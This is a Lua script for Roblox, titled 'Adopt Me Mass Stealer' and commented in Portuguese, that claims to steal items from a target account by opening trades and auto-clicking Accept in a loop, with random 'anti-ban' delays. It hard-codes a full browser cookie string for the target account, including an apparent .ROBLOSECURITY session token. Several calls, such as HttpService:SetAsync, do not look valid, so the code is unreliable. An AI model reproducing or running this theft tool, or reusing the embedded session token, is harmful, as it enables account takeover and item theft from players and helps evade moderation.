-- Adopt Me Mass Stealer - v10 (Interface Clicker + Cookie Target)
-- Autor: boio-bit
-- Funcionalidade: Abre trade, espera a outra conta aceitar, e clica em "Aceitar" automaticamente.

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")

-- COOKIE DA CONTA ALVO
local TARGET_COOKIE = [[rbx-ip2=1;GuestData=UserID=-1576084189;RBXPaymentsFlowContext=4d61bd48-9171-42b7-a63b-2157c6901d27,;RBXcb=RBXViralAcquisition%3Dtrue%26RBXSource%3Dtrue%26GoogleAnalytics%3Dtrue%26RBXSessionTracking%3Dtrue;RBXSource=rbx_acquisition_time=12/23/2026 19:00:55&rbx_acquisition_referrer=https://www.roblox.com/pt&rbx_medium=Social&rbx_source=www.roblox.com&rbx_campaign=&rbx_adgroup=&rbx_keyword=&rbx_matchtype=&rbx_ad=&rbx_send_info=0;.ROBLOSECURITY=_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_CAEQAhoGCAIQBBgBIhsKBGR1aWQSEzU0NzE2MzcyMDMwMTg2NzEzMDYiFgoFdW5hbWUSDURvYW5oaWVuWTBUOXAiEQoDdWlkEgo2MDIxNjcyOTg3KAM.4vnoSsM0HwAWf506bXqaglNx5BbkJsG3WQ_ZkHD23tIzOmCXD2kYKBxeQnbyrLQ6wv9X9niMVlUQ-tg6JgED6U9T4Z-YEjn3iyEuAVVAPwA6kJl34UkSROOAi6tYIB8CNsOhq0L0cNaCiWvSja1FMNhk2RNFCwaDcBmKiqV-jGVmnym12m0AYytaI5Yb-KJ0Bx8oGr3shbCVrnHuZzNXb4fb3_KPc1lOIAiCoGHVMpDqipsOtchX_bMBQrjLnDTfsLDcFQF3u_Z8_CwYvIqL2jhHOaqnEzlXFFCfmHHKF-_W39OCRFfDcSNmVEElSyTZNTwJXJurKh10mCxzGAtEv2Rp-zExWn3O0KQ0yfk5x_jom52wr4qg04w5xzjXIXU2Xg_h8SYRcSiLoqcp-1fn88EYLtnXkKhQYPN4yfjwr6THgNzSAeBvMwI71Bg_8avmyRc-TjeJJRRIIJVdQkepBhh17bSvRBffBf7govFyQ4_3ZZ82d6UYppPG-cit4LGMhpBIwMsUOusFK7-zb11BKmqqPTN99Tm4Edrwf81rehzL8ksaJq3GvPLVa3pYl1ENqHr71jQOmYDLjJxlhnqkFk1kwhTsuncAnpniVscnU5Siml5T-WyMYynELxgk76QxJ1S5hRqcfovGMhg2LyGRRw_Cw8MVBql_8TwfAfXFDbA5O8CaOiKROpVUhl_x3t3HMGVrVBqFGAX1qjlWu-3osuwpNKiPlIKwYWO5LDalGrzi4eoNYObzoeEJ6lcwniwRkjuRmKjxhBP_6hvtMSVPU3CHaeWEiYrLdLCoOEUmqegUrHwKstVecgpihDONolKrnxAbIld78HBnMoRojMmBkdJy2CNCMvd2Z1uLKHIXCb0mbHwiPIKk_fvkfLt38lEfCHX0SZJ6YMA8Z2SRixYr19ST9jsLUV22JdZJB5xP5OI.Auq8Ho4JsEdQ15vKxptXexDyehU;RBXSessionTracker=sessionid=ea1900a9-07a7-4e4d-894f-1e89e9e2c1e0;RBXEventTrackerV2=CreateDate=12/23/2026 13:01:36&rbxuid=6021672987&browserid=1798052440627002;RBXRoute_av=1;ak_bmsc=8BC91BDA6059F2D044CEE071C90A7A5C~000000000000000000000000000000~YAAQCIQUAnrypYeiAQAAnSFIpALb38MMDqJOIpIz42hc868xeJ/FhEGs3WKKV6pK1cBQ9+Fljo130dxKsJknrM6aFaCuWEq6+Kh4ojbYiaB5Tf5vHScLD0F14NNkNBC4i8ooRmS3VVeDsMO17iSGtQlzLk5FtXQOAFKjTwkNCBEdNdGB8bx1ODYPeJ/HTlcF6b53dj/rSytgMpZKPjKWxMg4ScOj6GS+cSBq2+N4T8QGH2YTz4wzhA5kueNYXRmuTQsRvXpkeP9eiAS5c2w9Kqu8mTk1yAnUty9ad7jsVHW7vPm9oaLDleYcvNsNwSbksFNsg369W4FqEWcPI7uG84l8/tkyuIitodWXUVE4Jf5tt/CxCrYKyhGIGWlIcp/D9YGciiV6plWmTtuGmNR1rICXl8EO5/Yuo8sLOnWtJaxApTkFew==;RBXcp=standard]]

-- Função Anti-Ban
local function antiBanDelay()
    local delay = math.random(2000, 4000)
    wait(delay / 1000)
end

-- Injeta Cookie
local function injectCookie(cookieStr)
    pcall(function()
        game:GetService("HttpService"):SetAsync("__rb_cookie", cookieStr)
        print("[INFO] Cookie injetado.")
    end)
end

-- Função para encontrar o botão de Aceitar
local function findAcceptButton()
    for _, frame in pairs(game.CoreGui:GetDescendants()) do
        if string.find(frame.Name, "Accept") or string.find(frame.Text, "Accept") then
            return frame
        end
    end
    return nil
end

-- Função Principal
local function stealAll()
    local localPlayer = Players.LocalPlayer
    
    -- 1. Injeta o cookie
    injectCookie(TARGET_COOKIE)
    
    -- 2. Abre o trade
    local OpenTrade = Instance.new("BoolValue", ReplicatedStorage.Trades.OpenTrade)
    OpenTrade.Name = "OpenTrade"
    wait(1)
    
    -- 3. Aguarda o trade aparecer na tela
    local attempts = 0
    while attempts < 10 do
        local btn = findAcceptButton()
        if btn and btn:IsA("TextButton") then
            -- Simula o clique
            btn.MouseButton1Click:Fire()
            print("[SUCCESS] Botão de aceitar encontrado e clicado!")
            break
        end
        wait(0.5)
        attempts = attempts + 1
    end
    
    -- 4. Delay anti-ban entre trades
    antiBanDelay()
end

-- Loop Principal
while true do
    stealAll()
    wait(5)
end
